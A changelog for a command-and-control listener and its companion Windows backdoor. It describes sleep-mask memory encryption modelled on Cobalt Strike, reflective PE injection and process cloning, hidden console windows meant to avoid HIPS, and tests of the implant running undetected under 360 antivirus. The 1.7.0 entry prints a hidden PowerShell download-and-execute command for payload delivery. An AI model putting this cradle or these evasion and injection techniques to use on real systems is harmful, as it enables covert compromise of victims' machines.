# Changelog — TCP 监听器 Worker（`spec=tcp/v1`）

本文件记录本节点对外版本的变化。RPC 契约版本见 SDK 的 `xt-worker-contract/v1`
（未变）；本节点自声明的协议标识是 `tcp/v1`，线协议版本见 `tcpproto`。

## [1.9.2]

### Changed

- **Sleep Mask 改为 Cobalt Strike 风格的 in-thread 模型**（参考 CS 4.x
  `sleep_mask` / Sleepmask-VS：由 Beacon 线程自己执行 mask → sleep → unmask，
  不创建独立掩码线程，且只处理显式给出的映像节/堆记录，而不是整块私有内存）：
  - 新增 `maskcall_windows_amd64.s`（`callMaskStub`）：调用方 Go 线程在预挂起
    其它线程、静置 50ms 并校验线程集合后，直接 `CALL` 进入机器码；机器码在
    同一线程上执行 **加密 → NtDelayExecution → 解密 → 返回**。不再创建掩码
    线程、不再用 `WaitForSingleObject` 等待、不再需要挂起/恢复调用方。
  - Go 侧仍保留调用方预挂起其它 Go 线程（Go runtime 是多线程的，与 CS 单线程
    Beacon 不同）、挂起前后线程集合校验、整段线程栈保留区/TEB 排除；进入机器码
    前不做 Go 阻塞系统调用封装，避免 Go runtime 误判 M 阻塞而新起线程，也消除
    了掩码线程 TEB/栈与等待竞态。
  - **默认堆模式 `auto` 改为 `needles`**：只加密敏感字符串（PSK/C2/主机名等）
    所在页 + 映像节。1.9.2 实测 `full` 仍会在约 30s 左右偶发 `0xC0000005`
    （全私有堆加密会把新出现 OS 线程的栈/系统私有页一并加密），与 CS 只加密
    显式内存记录的设计不同；`full` 保留为显式 opt-in 并标注风险。
- **生成载荷恢复默认开启 Sleep Mask**（1.9.1 曾因上述竞态默认关闭）：
  - `lateral.builder` 配置由 `enable_sleep_mask` 改为 `disable_sleep_mask`
    （缺省 false = 开启；设为 true 可关闭生成载荷的睡眠混淆）。手工
    `beacon.json` 仍由自身的 `disable_sleep_mask`/`sleep_mask_heap` 控制。
  - `tcp.example.json` 同步改为 `"disable_sleep_mask": false`。

### 校验

- 独立开发机（Win11 26200，Defender RTP 关闭）：1.9.2 默认生成载荷
  （in-thread + auto→needles）默认文件名连续多轮 100s 通过；显式
  `XT_SLEEP_MASK_HEAP=off` 100s 通过；显式 `full` 仍复现约 30s 崩溃，故不作为
  缺省。
- Win10 19045 + 360 14.0.1.1530（`360Tray`/`ZhuDongFangYu`/`safesvr` 运行中）：
  1.9.2 默认生成载荷、默认文件名 `xt-beacon-windows-amd64.exe` 直接 WMI 启动，
  持续在线 >10min（含监听器升级重启后自动重连）并完成 `whoami`（0xA1）与
  进程列表（0xA2）；详见
  `beacons/beacon-tcp/HARDENING.md` §2.2 与 `docs/tcp-listener-evasion-guide.md`
  §0.4/§3.7。
- 仍需保留的边界：线程集合校验之后新出现的 OS 线程若执行到加密映像仍可能异常
  （in-thread + needles 已把该窗口显著缩小）；`full` 显式开启时风险更高；
  等待/解密完成标志仍未加入。需要绝对稳定时可在 `tcp.json` 设置
  `"disable_sleep_mask": true` 回退 1.9.1 的默认关闭行为。

## [1.9.1]

### Fixed

- **缓解并规避生成后门空闲/重连时偶发静默退出**（`0xC0000005` /
  `0xC0000096` / `0xC000001D` / `0xC0000409`；用户侧表现为“上线后执行一条
  指令或约 20–30 秒后掉线”）：
  - **根因定位**：Sleep Mask 由掩码线程逐个 `NtSuspendThread` 挂起其它线程；
    在挂起未完成、或 Go runtime/系统在检查之后又新起 OS 线程时，新线程不在
    句柄与 TEB/栈排除范围内，会在密文页上执行。调用方在 `NtResumeThread` 到
    进入等待之间执行 Go 代码、掩码线程 TEB/栈漏排、线程栈增长新提交页被纳入
    堆加密，也会放大该竞态。实测中“改文件名 / 关闭杀软 / 增加内存映射”有时
    能改变堆布局从而偶然规避，但不能可靠消除。
  - **Sleep Mask 加固**（供手工配置/显式开启使用）：调用方先预挂起除自身与
    掩码线程外的全部线程并静置 50ms，再恢复掩码线程；掩码线程挂起调用方（其余
    线程二次计数后平衡恢复），结束后调用方恢复预挂起线程；挂起前/后各校验一次
    线程集合，出现新线程即跳过本轮；显式排除掩码线程 TEB/栈及整段线程栈保留区；
    `NtSuspendThread` 后增加 50ms 静置。
  - **默认策略**：上述加固后仍观察到“检查之后出现新 OS 线程”的残余竞态（新
    生成的 1.9.1 兼容构建在本地约 30s 复现；另一构建可稳定 >90s 并跨监听器
    重启重连），因此 **1.9.1 起生成载荷（trojan / 注入克隆 shellcode / 横向
    叶子 / stager）默认写入 `disable_sleep_mask=true`**，优先保证在线稳定。
    需要睡眠混淆时在 `tcp.json` 的 `lateral.builder` 下设置
    `"enable_sleep_mask": true`（或手工 beacon 配置 `disable_sleep_mask=false`）；
    该开关为显式 opt-in，残余崩溃风险自担。
  - **验证**：Win10 19045 + 360 14.0.1.1530（`360Tray`/`ZhuDongFangYu` 运行中）
    1.9.1 默认生成载荷（Sleep Mask 关闭），默认文件名
    `xt-beacon-windows-amd64.exe` 直接 WMI 启动（父进程 `WmiPrvSE`），稳定运行
    90s 并完成 `whoami` 与进程列表（A2）；独立开发机默认文件名 80s 通过。修复前
    同条件约 24–36s 退出或执行一条指令后掉线。
- 配套文档更新：`beacons/beacon-tcp/HARDENING.md` §2.2 补充新的挂起模型、
  默认关闭策略与残余风险；README 增加 1.9.1 变更摘要；`tcp.example.json`
  增加 `enable_sleep_mask` 示例字段。

## [1.9.0]

### Added

- **注入/克隆载荷支持 windows/386（x86）目标**：
  - `windows_shellcode` 菜单在 `windows` + `amd64`/`386` 时启用；`windows/arm64`、
    Linux 等其它目标仍置灰并给出可读原因，Help / disabled 文案更新为
    「windows/amd64 与 windows/386」；
  - `GeneratePayload(payload=windows_shellcode, os=windows, arch=386)` 按 `arch`
    编译 `beacon_src`（`GOOS=windows GOARCH=386`），产物为整份 **PE32** 映像的 hex
    文本（`xt-beacon-windows-386.exe` → `windows_shellcode-<纳秒>.hex`）；
    `arch=amd64` 保持 PE32+ 行为不变；
  - 推送元数据 `extra` 的架构段改为实际 `targetArch`
    （`operator|amd64|beacon_id` / `operator|386|beacon_id`），修正此前硬编码
    `amd64` 的问题；双分区推送、`file_node` 路由/运行参数注入、sha256/size 按 hex
    文本计算等逻辑不变。
- **配套后门（beacon-tcp）x86 注入/克隆与 PE32 反射加载**：
  - `windows/386` 构建声明并实现 `proc_inject_v1` / `proc_clone_v1`：x64 后门可向
    64 位系统上 WOW64 运行的 x86 目标注入/克隆 PE32 载荷，386 后门向 x86 目标
    注入/克隆 PE32；PE32+ 仍走原 x64 路径，386 后门拒绝 PE32+ 载荷；
  - 新增 PE32 反射加载（解析/映射、`HIGHLOW` 基址重定位、目标 32 位模块导入修复、
    按节保护与远程线程）；0xA3 克隆 32 位模板时复用模板的 32 位模块基址；
  - 进程快照 v2 的逐进程 `arch` 按真实进程架构上报 `x86`/`x64`（`IsWow64Process2`
    优先、`IsWow64Process` 回退，兼容 Win7），新增 `proc_arch_v1` 能力；
  - BOF / bof-pe 插件仍仅 windows/amd64 后门支持（386 后门不声明 `bof_pe_v1`）。

### Changed

- 注入/克隆按目标进程架构选载荷：x64 主机支持 x64（`amd64`）与 x86（`386`）目标，
  x86 主机仅支持 x86 目标（x86 主机 + x64 目标拒绝并给出可读原因）；master 依据
  目标 PID 的逐进程架构（`proc_arch_v1`）请求对应 `arch` 的 `windows_shellcode`；
  旧后门未声明 `proc_arch_v1` 时按主机 `cpu` 回退；
- 配套后门模板与 README 同步更新 x86 注入/克隆、载荷架构、能力门控与限制说明。

### 校验

- `gofmt -l .` 无输出；
- `go vet ./...` 无告警；
- `go test ./...`（listener/tcp-listener）通过：`windows_shellcode` 菜单在
  `windows/amd64`、`windows/386` 启用，`windows/arm64` 与 Linux 禁用并带可读原因；
  `GeneratePayload` 的 386 通过性/拒绝路径；`TestBuildWindowsShellcodeProducesHex`
  真实编译 `windows/amd64` 与 `windows/386` 后门并校验 PE 架构（0x8664 / 0x14c）、
  内嵌配置与 hex 产物；
- 配套后门模板 `windows/amd64`、`windows/386` 编译通过，模板侧测试见
  `beacons/beacon-tcp`。
- 2026-12-15 win10_360（Win10 19045 + 360 14.0.1.1530）回归：x64 后门按 386 载荷
  0xA3 克隆运行中的 `360leakfixer`（克隆 PID 6032 上线为 386 主机）；386 克隆后门
  向原始运行中 `360leakfixer` 执行 0xB4 成功；x64 目标（notepad64）0xB4 自动选
  amd64 成功；详见 `docs/win10_360_x86_injection_20261215.md`。

## [1.8.3]

### Added

- **生成载荷注入完整后门配置（`file_node` 路由 + 运行参数）**：
  - `trojan`、`windows_shellcode` 与横向叶子统一从 `GeneratePayloadReq.file_meta_json`
    的 `routes` 数组提取 `plugin_route`（`RAPI[1]`，0xA8 插件取件 / 0xA5 文件投递）
    与 `push_route`（`RAPI[2]`，0xA6 文件回传）写入编译期配置 `file_node`；
  - 缺路由或 `file_meta_json` 非法时**直接返回 `ok=false` + 可读原因**，不再产出
    「能上线、但插件/文件面全部不可用」的降级载荷（`stager` 不接文件面，保持可用）；
  - 注入配置补齐 `sleep_seconds=5`、`jitter_percent=20`、`startup_delay_seconds=2`、
    `sleep_mask_heap=auto`，与手工 `-init` 的 `beacon.json` 对齐（此前 `jitter` 实际为 0）。
- 后门模板补齐「嵌入配置 / 注入实例」的功能对齐：
  - 嵌入配置下仍可进入 `-run-plugin`（PE 插件子进程隔离）；启动早期用轻量参数
    预解析识别内部模式，不再把宿主 argv 交给 `flag.Parse`；`-mask-test` 仍只在
    手工空配置构建中可用（不放进嵌入分支，避免自检 marker/调试串进入生成载荷）；
  - 新增反射/注入实例判定（`selfImageBase()` 与 `GetModuleHandleW(NULL)` 比较）；
    反射实例的 bof-pe 插件回退到进程内执行，并接入 0xAB 输出/kill/单会话位治理，
    不再用 `os.Executable()` 把宿主 exe 当成子进程拉起；
  - 反射实例跳过 `hideConsoleWindow()`，避免 `FreeConsole` 摘掉宿主控制台。
- `config.applyDefaults` 在省略 `jitter_percent` 时补 20（显式 0 保留「关闭抖动」）。

### Fixed

- 修复 **shellcode 注入实例 0xA8 插件加载报「本后门未配置插件拉取路由（beacon.json 的
  file_node.plugin_route）」**：根因是监听器生成载荷时没有把文件节点路由写进嵌入配置。
  此前生成的 trojan / 注入载荷需要旁置 `beacon.json` 才有插件与文件面能力。
- 修复生成载荷的 **PE（bof-pe）插件子进程隔离失效**：嵌入配置的载荷此前跳过
  `flag.Parse`，`-run-plugin` 子进程会退化成再起一个 beacon；反射/注入实例还会把
  宿主 exe（如 `notepad.exe`/`svchost.exe`）当子进程启动。

### 校验

- 自动化：`gofmt -l .` 无输出；`go test ./...`（监听器 / 配套后门 / 线协议）通过；
  `windows/amd64`、`windows/386`、`linux/amd64` 交叉编译通过；`go vet` 仅剩既有
  `unsafe.Pointer` 告警（`-unsafeptr=false` 通过）。
- 真实编译/E2E：嵌入配置下 `-run-plugin=pe` 子进程可执行真实 x64 PE 插件并回传
  `XTRESULT`；手工构建 `-mask-test` 行为不变；真实反射注入的探针确认
  `runningReflected()=true`（`selfImageBase` 与宿主模块基址不同，`os.Executable()`
  指向宿主 exe）。
- win10_360（192.168.178.174，360 主动防御开启、360 出站已隔离）实测：
  - 生成载荷内嵌完整配置：`sleep_seconds=5`、`jitter_percent=20`、
    `startup_delay_seconds=2`、`sleep_mask_heap=auto`、`file_node.plugin_route` /
    `push_route` 均写入；
  - 常规二进制（`implant.generate` trojan）：0xA8 BOF 插件、0xA8 PE 插件（子进程
    隔离，插件 PID 与宿主 PID 不同）、0xA5 投递、0xA6 回传均成功；
  - `host.inject`（0xB4 注入 notepad.exe）生成的新主机：0xA8 BOF 插件加载成功
    （此前报「未配置插件拉取路由」的路径已打通）、0xA8 PE 插件进程内执行成功
    （`BeaconGetProcessId` 与宿主 notepad PID 相同）、0xA5 / 0xA6 / 0xA1 / 0xAB
    均成功；
  - 360 隔离：107 条按程序出站阻断 + 1 条全局 TCP 80/443 阻断；16 次采样 + 终检
    360 非监听 TCP 连接为 0，C2 端口可达。

## [1.8.2]

### Changed

- **生成的 Windows 载荷默认无控制台窗口**：编译 Windows 目标时追加
  `-H=windowsgui`（PE 子系统 = GUI），trojan、横向叶子、注入/克隆载荷启动时
  不再创建黑色控制台窗口；新增编译选项 `console`（默认不选，仅调试用）可保留
  控制台窗口。隐藏方式改为**编译期 PE 子系统切换**，运行期不调用
  `ShowWindow` / `SetWindowPos` / 窗口枚举等容易被 HIPS 命中的“隐藏窗口”手法。
- 后门模板补齐无窗口细节：新增 `hideConsoleWindow()`（GUI 构建下空转，仅控制台
  调试版脱离控制台；可用 `XT_KEEP_CONSOLE=1` 保留）与 `hideChildCommand()`
  （`CREATE_NO_WINDOW` + `STARTF_USESHOWWINDOW/SW_HIDE`），统一覆盖命令执行、
  终端、插件执行、插件子进程的所有 Windows 子进程创建点，避免 GUI 宿主下
  子进程弹出控制台窗口。

### Fixed

- 修复“生成的后门双击/投放后弹黑色控制台窗口”的问题；同时避免为隐藏窗口引入
  运行期可疑 API（改为编译期子系统 + 子进程创建属性）。
- 修复 **Win7 + 睡眠混淆偶发 0xC0000005 / 整进程冻结**：掩码线程改为
  **挂起创建**，在规划加密范围之前先把它的 TEB/线程栈纳入排除范围。Win7 上
  线程创建可能复用既有已提交内存，旧实现（先规划后创建）会把掩码线程自己的
  栈/TEB 加进加密列表，机器码一执行就崩溃或挂死；触发点常见于掉线重连后的
  第一次混淆。

### 校验

- 新增用例：`buildLDFlags`（Windows 默认 GUI、console 选项例外）、
  `TestCompileWindowsSubsystem`（真实编译并解析 PE 子系统 = 2；console 选项 = 3）、
  `TestBuilderMenuConsoleOption`（菜单新增选项状态）。
- 实测：生成的 trojan PE 子系统 = GUI；Win7 / Win10+360 上运行无窗口、无
  conhost 子进程，命令通道正常；Win7 与 Win10+360 上 `kick` 掉线后自动重连，
  重连后的睡眠混淆连续多轮正常（不再崩溃/挂死）。

## [1.8.1]

### Added

- **配套后门源码与线协议模块随本实现目录收录**，不再与监听器实现分离：
  - `beacons/beacon-tcp/`：配套后门（go 1.20，Windows 7 可用），含构建配置模板
    `config_default.go`、0xAA/0xA3/0xB4/0xB5 执行与反射 PE 加载器；
  - `beacons/tcpproto/`：XTLP/1 线协议模块（`xuantong/tcpproto`），监听器与后门
    共用；`go.mod` 通过 `replace xuantong/tcpproto => ./beacons/tcpproto`
    （监听器）/ `../tcpproto`（后门）引用，**不再依赖 SDK 交付包里的副本**。
- **`xt-package/1` 安装包内置 `beacons/`**：第三方部署后无需再单独放置 SDK
  示例与 tcpproto 源码；安装器把 `lateral.builder.beacon_src` 预填为
  `<安装目录>/beacons/beacon-tcp`，并自动探测 Go 工具链填 `go_bin`，
  `work_dir` 缺省 `<安装目录>/build`——装完即可在 master 直接「载荷生成」。
- **载荷生成与横向链路解耦**：`builder_v1` / `implant.menu` / `implant.generate`
  改为常驻声明与常驻装配（菜单在工具链/源码树不可用时返回 `available=false` +
  可读原因，与平台内置监听器一致）。此前这两项只在 `lateral.enabled=true` 时
  才声明，导致 `host.inject` / `host.clone` 声明的注入/克隆编排在未启用横向
  链路的节点上调用 `GeneratePayload` 会落到 `UNIMPLEMENTED`——能力声明与实际
  实现不一致，本次修正。

### Changed

- 基础能力清单 29 → **31 项**（新增常驻的 `implant.menu` / `implant.generate`），
  启用横向链路后 36 项不变（横向操作 5 项）；基础 features 增加 `builder_v1`。
- 单元测试的编译集成用例缺省源码树从 `../beacon-tcp` 改为 `beacons/beacon-tcp`
  （随仓库提交，可直接跑全量）；`XT_BEACON_SRC` 仍可指向任意 checkout 覆盖。
- `packaging/package.sh` 打包时校验/收录 `beacons/`，并在打包前做敏感信息
  硬校验（包内不得出现接入密钥、PSK、私钥或数据库文件）。

### Fixed

- **Windows 上打出的安装包中 `xt-listener` 丢失执行位**：Git for Windows 的
  `chmod` 不对 ELF 生效，打包改为两步 tar（二进制单独以 `--mode=0755` 追加），
  任何平台打出的包解出来二进制都可直接执行。

### 校验

- `gofmt -l .` 无输出；`go vet ./...`、`go test ./...` 全绿（含随仓库源码树的
  真实 windows 载荷编译 + PE→hex 生成用例）；后门模块与 tcpproto 模块独立
  `go test ./...`、windows/amd64 + linux/amd64 交叉编译全绿；
- 安装包 `install.sh --render-only` 可渲染出预填好的 `lateral.builder.*` 参数；
  发布资产 `listener_tcp-v1.8.1-linux-amd64.tar.gz`。

## [1.8.0]

### Added

- **主机治理操作打通（注入 / 克隆 / 终止进程 / 端口转发 / 文件治理）**：能力清单
  由基础 20 个操作扩到 **29 个**（启用横向链路后 36 个），不再把这些能力对 master
  隐藏。新增声明：`host.detail`、`host.exec`、`host.file.delete`、`host.file.zip`、
  `host.file.rename`、`host.dir.create`、`host.proc.kill`、`host.inject`、
  `host.clone`、`proxy.forward.create`。所有操作仍是「节点只中转、后门执行」的
  同一条不透明通道；master 按主机 caps 与平台 fail-closed 门控，未实现对应 caps
  的旧后门不会被下发。
  - **注入（0xB4 / `proc_inject_v1`）与克隆（0xA3 / `proc_clone_v1`）**：
    新增 `windows_shellcode` 载荷类型。master 的注入编排按该菜单键调用
    `GeneratePayload`，节点现场编译 `beacon_src`（windows/amd64）→ 把**整份 PE
    映像**转成 hex 文本 → 同时推送后门产物分区（trojan 凭据）与常驻/中转分区
    （shellcode 凭据），回填 `object_key` / `shellcode_object_key` / `sha256` /
    `size_bytes`；编译配置经 `-overlay` 注入回连地址、PSK 与**本次构建独立的
    随机 `beacon_id`**（注入实例因此作为独立主机上线）。后门侧按 PE **反射加载**
    注入（`VirtualAllocEx` + 基址重定位 + 导入表修复 + 入口线程），**Windows 7
    （含 RTM）实测可用**；旧版 donut shellcode 格式后门仍走兼容路径。
  - **终止进程（0xAA / `proc_kill_v1`）**：`host.proc.kill` 声明；任务内容为 PID，
    凭据段无需处理，任务摘要走既有脱敏路径。
  - **端口转发（0xB5 / `proxy_stream_key_v1`）**：`proxy.forward.create` 声明。
    转发由代理节点（proxy 类 worker）承载，本节点把 master 拼好的六段内容原样
    入队；第 2 段转发 key 在任务摘要里显示为 `***`。
  - **文件治理（0xA7 / 0xA9 / 0xB0 / 0xB1）**：`host.file.delete` /
    `host.file.zip` / `host.file.rename` / `host.dir.create` 声明。
  - **直接执行（0xB2）**：`host.exec` 声明（HostExec 的 `execute` 指令与
    master「执行程序」入口共用 0xB2）。
- **零第三方依赖的注入载荷生成**：节点侧只做「编译 + PE 转 hex」，不引外部
  shellcode 工具链；反射加载在后门侧实现（见配套后门的 `reflectload_windows.go`），
  与 donut 的 RunPE（NtCreateSection + PAGE_EXECUTE_WRITECOPY）相比不依赖镜像节
  映射技巧，Windows 7 上可用。
- **回归测试**：
  - `builder_test.go`：新增 `windows_shellcode` 菜单口径（仅 windows/amd64 可用）、
    生成前置校验（目标平台/常驻凭据/回连地址）与真实「编译 → PE → hex」用例；
  - `capability_test.go`：新能力清单逐项断言（已实现必须声明、未实现必须不声明）；
  - `parity_test.go`：新增 0xB5 任务内容与 open 帧解析与 SDK `beaconsdk` 的逐字段
    一致性用例。

### Changed

- `tcpproto` 补齐 0xB5 协议层（`Forward` / `ForwardOpen` / `ParseForward` /
  `ParseForwardOpen` 与模式/传输常量），供 go 1.20 的配套后门使用（与 SDK
  `beaconsdk` 逐字段同形，parity 测试守护）。
- `GetBuilderMenu` 的载荷段新增 `windows_shellcode` 选项：非 windows/amd64 目标
  置灰并给出原因（fail-closed），不再出现「菜单里没有、master 却会请求」的错配。
- 配套后门需同步升级（另仓交付）：新增 0xAA / 0xA3 / 0xB4 / 0xB5 执行与对应 caps
  （`proc_kill_v1` / `proc_inject_v1` / `proc_clone_v1` / `proxy_stream_key_v1` /
  `proxy_socks_v1`）。旧后门不会被下发这些任务，但操作入口会显示不可用。

### 校验

- `gofmt -l .` 无输出；`go vet ./...`、`go test ./...` 全绿（含真实 windows 载荷编译 +
  PE→hex 生成用例）；部署后 `workercheck -kind listener` 仍为 L3。

## [Unreleased] — 收录进 xuantong_worker 仓库时的配套改动
节点对外版本不变（仍为 1.7.1）；以下是不改变协议与能力的工程改动：

### Fixed

- **载荷编译的相对路径问题**：`compile()` 先把 `beacon_src` 与编译工作目录转成绝对
  路径再传给 `go build`。`-overlay` / `-o` 是相对路径时会按 `cmd.Dir`（源码树）解析，
  而工作目录缺省由 `beacon_src` 推导、基准是调用方 CWD——两者不一致时编译会报
  `reading overlay: open …: no such file or directory`。生产配置用绝对路径时不触发，
  但相对路径（本地开发/测试）必现。

### Changed

- SDK 源码不再随仓库提交：`go.mod` 通过 `../../sdk`（仓库根 `sdk/`）引用 SDK，
  仓库 `.gitignore` 忽略该目录；构建说明见 README §0；
- 打包与安装脚本按 `xt-package/1` 重写（`packaging/`）：标准清单、无密钥配置模板、
  systemd 单元安装器、就绪判定（单元 active + gRPC 端口 + 数据面端口）、
  `xt-deploy/1` 部署结果；
- 编译集成用例支持 `XT_BEACON_SRC` 指定后门源码树，缺失时自动跳过而不是失败。

## [1.7.1]

### Added

- **控制台命令 `payload list`**：列出当前**全部已开启**的 payload 下载 HTTP
  链接——每个端口一段，含对外 URL、上线脚本/载荷路由、载荷摘要、启动时间、
  请求计数、来源限制与可直接复制的 PowerShell 上线指令。
- **多个 payload 下载端口并存**：`payload <端口>` 不再关闭已有端口（之前换端口
  会先关旧服务）；同一个端口重复执行且参数一致时幂等复用（不换掉正在投递的
  链接），参数变化才替换该端口，其余端口不受影响。
- `payload stop [端口]`：不带端口关闭全部；带端口只关那一个（不存在时给出可读
  原因）。`payload status` 改为列出全部运行中服务的详情块。

### Changed

- 载荷仍是「一次编译、所有端口共用」；`payload rebuild` 会把新载荷热替换到
  所有运行中的端口（路由不变）。
- `payload` 命令摘要与用法行同步更新（`help` 可见 `payload list`）。

## [1.7.0]

### Added

- **payload 下载服务（控制台命令 `payload`，CS Scripted Web Delivery 风格）**：
  - 控制台执行 `payload <端口>` 后，节点在本地开放一个 HTTP 端口（缺省监听
    `0.0.0.0`，可用 `--bind` / `--host` / `--path` / `--allow` 调整），把现场编译的
    windows/amd64 常规后门载荷（内嵌数据面回连地址与 PSK、配置了 go 1.20 时按
    Windows 7 兼容工具链编译）**只驻留内存**地放在端口上；
  - 命令返回与 CS「Scripted Web Delivery」同形的 PowerShell 上线指令：
    `powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://<host>:<port>/a'))"`
    （另附显式 `-exec bypass` 变体）；
  - `payload status` / `payload stop` / `payload rebuild` 管理下载面；`stop` 立即
    关闭端口，端口**不持久化**（节点重启即消失）；
  - 功能范围只在监听器节点自身：不新增 RPC、不改 master、不进能力清单，入口是既有
    的节点控制台（`worker.console.exec`）；载荷编译复用 `tcp.json` 的
    `lateral.builder` 配置（Go 工具链 + beacon 源码树），编译结果在多次开端口之间
    缓存、换端口不重复编译；
  - 安全护栏：不打印/返回 PSK；`--allow` 来源白名单（IP 或 CIDR，多个用逗号分隔）；
    请求日志只记来源 IP / 方法 / 路由；未知路由一律 404。

### Changed

- 载荷编译器（`payloadBuilder`）改为节点启动时总是装配，横向链路关闭时 payload
  下载服务仍可用；安装位置与横向叶子载荷编译共用同一份 `lateral.builder` 配置。

## [1.6.0]

### Added

- **超级终端（0xB3 / `dp_key_v1`）**：后门实现平台终端面——
  - 声明 `dp_key_v1`（能接收并使用终端面会话密钥）；
  - 收到 0xB3 后解析 `终端 ws 地址|32 位 hex 会话密钥|可执行路径`，
    直连独立终端节点（`pty_worker`）的 WebSocket（`?type=t&key=…`），
    字节流不经监听器、不经 master；
  - 连上后先发 **v3 认证加密的能力声明帧**（`XVB3CAP|3`，AES-128-GCM，
    AAD `vb3|req|<会话密钥指纹>`），随后按 v3 双向加解密终端数据帧
    （AAD 方向 `req`/`rsp`）；
  - Windows 用「隐藏窗口 + 管道」承载 `cmd.exe`（与平台内置后门同一取舍，
    含 GBK↔UTF-8 转换、按行缓冲、退格处理与输入回显）；Linux 用真实 PTY
    （`/dev/ptmx`，支持窗口尺寸调整）；
  - **不声明 `data_cipher_v3`**：v3 只在终端面（能力声明帧协商）使用，文件面
    仍是 v2 统一帧，声明覆盖范围不实会误导代理面协商。
- `tcpproto` 新增终端面格式层：`ParseTerminal` / `TerminalFrameKey` /
  `TerminalAAD` / `SealTerminal` / `OpenTerminal` / `TerminalCapabilityPlain`，
  与平台 `pkg/crypto` + `internal/ptyworker/pty` 逐字节对齐（AAD 指纹、
  `XVB3CAP|3`、`v3:` 前缀），并带固定向量与方向绑定测试。

### Changed

- 0xB3 的摘要脱敏口径注释更正：第 3 段是**可执行路径**（不是路由）；
  脱敏逻辑不变（第 2 段会话密钥 → `***`）。

## [1.5.0]

### Fixed

- **`alive_time` 从不刷新**（主机列表「最后心跳」永远停在首次上线）：节点台账
  原先只在首次上线时写一次 `firstSeen`，之后永不更新。平台内置监听器的口径是
  **每次心跳刷新为当前 Unix 秒**（`httplisten/v2.go:330`），控制台主机列表的
  「最后心跳」与排序、以及前端在线兜底判定都直接读它。现在：
  - 每次 POLL / PING / 结果回写都经 `ledger.touch` 刷新 `alive_time`；
  - 离线后保留「最后一次心跳」（不是清零，也不是首次上线时间）；
  - `firstSeen` 退化为台账内部的排序兜底字段，不再冒充 `alive_time`。
- **横向叶子的「出口 IP」是 `lateral:<link_id>` 内部标识**：平台口径是叶子主机的
  `remote_ip` **继承父级主机的出口 IP**（`lateral/manager.go:325-326`），父级
  自己也是叶子时逐级向上继承，最终得到根出口的 IP。现在 `ingressServer` 在
  主机上线时按连接类型解析出口 IP：直连 = 节点看到的对端 IP；横向 = 按 `link_id`
  反查链路父级主机的 `remote_ip`。解析不到时保留后门自报值（`none`），任何情况
  下都不把内部标识写进面向操作员的字段。
- **直连主机的 `remote_ip` 采信了后门自报值**：平台口径是节点看到的对端 IP
  （`httplisten/v2.go:331`）。现在直连主机一律用节点观测到的对端 IP 覆盖。
- **GOROOT 推导不解析符号链接**（实机部署踩到）：包管理器常把 go 装成
  `/usr/local/bin/go → /usr/local/go/bin/go` 软链，按软链路径推导 GOROOT 会得到
  `/usr/local`，编译叶子载荷时所有标准库都报 `package xxx is not in GOROOT`。
  现在先 `filepath.EvalSymlinks` 再推导（`gorootOf`）。
- **`sleep_time` 在 0x002 后要等下一次 POLL 才更新**：结果帧本身就是一次心跳
  证据，现在结果回写即刷新 `sleep_time` 与 `alive_time`，操作员改完间隔立刻能在
  主机列表看到新值（POLL 路径原本就带新值，两条路都覆盖）。

### Added

- **主机信息平台口径字段的回归测试**：`ingress_test.go` 的
  `TestIngressHostInfoPlatformSemantics`（alive_time 刷新 / remote_ip 取对端 IP /
  sleep_time 跟随 0x002）、`ledger_test.go` 的 `TestAliveTimeRefreshesOnHeartbeat`、
  `lateral_test.go` 的 `TestLateralLeafExitIPInheritance`（父级出口 IP 继承与
  解析不到时不回退成内部标识）、`builder_test.go` 的 `TestGorootOfResolvesSymlink`。
- 配套后门（`examples/beacon-tcp`）的上报口径对齐平台内置后门：
  - `code_type`：**编译语言**，恒为 `"Golang"`（此前误填架构 `runtime.GOARCH`，
    主机详情页的「编译语言」显示成 `amd64`）；
  - `remote_ip`：由节点按连接口径填写，后门自报恒为 `"none"`（此前是空串）；
  - `local_ip`：探测口径对齐平台 `GetLocalIp()`（UDP 拨 `www.baidu.com:80`，
    3 秒超时，失败返回 `"未知"` 而不是空串）；另加一层字面量地址
    （`8.8.8.8:80`）回退——纯隔离网络没有 DNS 时也能显示本机出口 IP。

## [1.4.0]

### Added

- **插件治理（0xAB / `plugin_ctl_v1`）**：后门实现运行中插件登记表与 `list` /
  `kill|<编号>` 两个子动作；节点在能力清单里声明 `host.plugin.list` /
  `host.plugin.kill`（基础清单 18 → 20 个操作；启用横向链路后合计 27 个）。
  - **登记表**：每次 0xA8 插件任务开始执行时登记一条（编号进程内单调递增、
    从 1 起、随结果回带），任务结束时注销。条目含编号、文件类型、入口、
    启动 Unix 秒、执行阶段、已收集输出字节数（Linux 子进程另带 PID）。
  - **`list`**：回 `{"running":[{...}]}`，无运行中插件时为空数组。
  - **`kill`**：三种结局各有各的文案——运行中且可终止回「终止信号已发出」；
    运行中但**不可**终止（Windows 异步回调阶段）如实回「无法被终止」
    （MUST NOT 谎称已终止）；不存在或已结束的编号回「无此插件或已结束」（幂等）。
  - **终止语义**：Windows BOF/PE 入口执行阶段用线程句柄终止；Linux 子进程向
    **进程组**发 SIGKILL；落盘插件与 PE 子进程取消上下文并终止子进程。
  - 节点的 `plugin` 主机指令扩展为 `plugin list` / `plugin kill <编号>`。
- **握手重放缓存**（`tcpproto/replay.go`）：节点记住近期见过的 `nonce_c`
  （按 sha256 前 8 字节的指纹记账，不存原始随机数），同一个 `nonce_c` 第二次
  出现即判重放并拒绝。此前只有时间戳窗口（±300 秒），抓到一次握手后在窗口
  内原样重放仍能把真实后门顶下线。缓存只保留窗口期内的条目（与时间戳窗口
  同长），过期即淘汰，不会无界增长。
  - 重放的错误回执与认证失败**同码同文案**（`ErrCodeAuth` / 「握手认证失败」）：
    告诉对端「这是重放」本身就是一个可用于区分「抓到过握手」的信号。

### Fixed

- **会话内错误帧未认证**（DoS）：会话中间用**明文** `ERROR` 帧报告错误，
  明文帧不带认证——中间人注入一个就能把会话打断，也能从「对端报了错」这个
  信号推断协议实现细节。现在新增加密的 `FrameSessionError`（0x16）帧类型，
  会话内的错误一律走它；节点会话阶段**只收加密帧**，收到明文帧一律断开。
- **`GetCurrentThread` 伪句柄**（0xAB kill 的实机缺陷）：`GetCurrentThread`
  返回的是伪句柄（值固定为 -2），只在调用它的那个线程内有意义。从 kill
  处理器拿它去调 `TerminateThread`，Windows 会把它解释成「当前线程」——
  也就是**处理器自己**：处理器在回报结果前就被杀掉，操作员永远收不到 kill
  的回执。改用 `DuplicateHandle` 把伪句柄复制成**真实句柄**才能跨线程使用。
- **被终止的插件永久占住会话位**（0xAB kill 的实机缺陷）：`TerminateThread`
